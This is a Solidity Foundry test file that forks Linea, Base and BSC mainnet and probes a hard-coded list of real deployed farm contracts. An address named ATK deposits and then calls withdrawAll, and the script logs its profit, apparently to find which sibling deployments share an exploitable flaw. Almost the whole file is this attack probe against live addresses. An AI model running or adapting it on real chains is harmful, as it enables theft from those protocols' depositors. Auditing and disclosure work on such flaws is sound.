// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
interface IERC20s { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function decimals() external view returns(uint8); }
interface IPCLs {
    function deposit(uint256) external;
    function withdrawAll() external returns (uint256);
    function balanceOf(address,uint256) external view returns (uint256);
    function totalSupply(uint256) external view returns (uint256);
    function depositToken() external view returns (address);
    function getAllPendingReward() external view returns (uint256);
    function totalRewards() external view returns (uint256);
    function compoundShareRate() external view returns (uint256);
}
contract EX53Siblings is Test {
    address constant ATK = address(0x1234567890AbcdEF1234567890aBcdef12345678);
    function probe(address farm,uint256 D) internal {
        uint256 snap=vm.snapshotState();
        address tok=IPCLs(farm).depositToken();
        uint8 dec;
        try IERC20s(tok).decimals() returns(uint8 d){dec=d;} catch {dec=6;}
        deal(tok,ATK,D,false);
        vm.startPrank(ATK);
        IERC20s(tok).approve(farm,type(uint256).max);
        (bool ok,bytes memory ret)=farm.call(abi.encodeWithSignature("deposit(uint256)",D));
        if(ok){
            uint256 sh=IPCLs(farm).balanceOf(ATK,1);
            (bool ok2,)=farm.call(abi.encodeWithSignature("withdrawAll()"));
            uint256 fin=IERC20s(tok).balanceOf(ATK);
            emit log_named_uint("  D",D);
            emit log_named_uint("   ok",ok2?1:0);
            emit log_named_uint("   shares",sh);
            emit log_named_int("   delta",int256(fin)-int256(D));
        } else {
            emit log_named_uint("  D",D);
            emit log_named_uint("   depFail",1);
            if(ret.length>=4){ bytes4 s; assembly { s := mload(add(ret,32)) } emit log_named_bytes32("   sel",bytes32(s)); }
        }
        vm.stopPrank(); vm.revertToState(snap);
    }
    function test_LineaAll() public {
        vm.createSelectFork("https://rpc.linea.build", 32957423);
        address[10] memory farms=[
            0x7811D7B33747F854cf918b9b64Ee4531944467C0,
            0xb9741079a300Cb3B8f324CdDB847c0d1d273a05E,
            0x94858183646c0622D424F06f506D0faef6c915CD,
            0x0e9871726415c845b7Bf0D46124654e4Fbc25D6A,
            0xE7cF8C560A01c476Cdd1d6dEA985cb9fa61B2A5B,
            0xb1d30C1901211704c85BE6A5f83edCCEbB15e91a,
            0x3c9814b133019CB1730a0E9696d8D5B14590206F,
            0x9571695FCEF88f3a3A69a0b1de31A77f4d6CCd70,
            0x93ADA4B5e50A72AEbc7D653694066a928E84Bfc7,
            0x6AC3D29d4162Bb2FADA6aE647aA6B0C5bBb73300];
        for(uint i;i<farms.length;i++){
            address f=farms[i];
            emit log_named_string("FARM",vm.toString(f));
            address tok=IPCLs(f).depositToken();
            emit log_named_address(" token",tok);
            emit log_named_uint(" idle",IERC20s(tok).balanceOf(f));
            emit log_named_uint(" ts1",IPCLs(f).totalSupply(1));
            emit log_named_uint(" pending",IPCLs(f).getAllPendingReward());
            emit log_named_uint(" totalRewards",IPCLs(f).totalRewards());
            emit log_named_uint(" rate",IPCLs(f).compoundShareRate());
            probe(f,100e6);
        }
    }
    function test_Base() public {
        vm.createSelectFork("https://mainnet.base.org", 73559000);
        address f=0xab9DFc658b4FEABe8D1096e8D4e0DdeC881aF352;
        address tok=0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
        emit log_named_uint("base_idle",IERC20s(tok).balanceOf(f));
        emit log_named_uint("base_ts1",IPCLs(f).totalSupply(1));
        emit log_named_uint("base_pending",IPCLs(f).getAllPendingReward());
        probe(f,1e6);
    }
    function test_BSC() public {
        vm.createSelectFork("https://bsc.publicnode.com", 140743100);
        address f=0x0B8c2385d1BD624e9a2d2e0751dDc38D5dACd423;
        address tok=0x55d398326f99059fF775485246999027B3197955;
        emit log_named_uint("bsc_idle",IERC20s(tok).balanceOf(f));
        emit log_named_uint("bsc_ts1",IPCLs(f).totalSupply(1));
        emit log_named_uint("bsc_pending",IPCLs(f).getAllPendingReward());
        probe(f,10e18);
    }
}
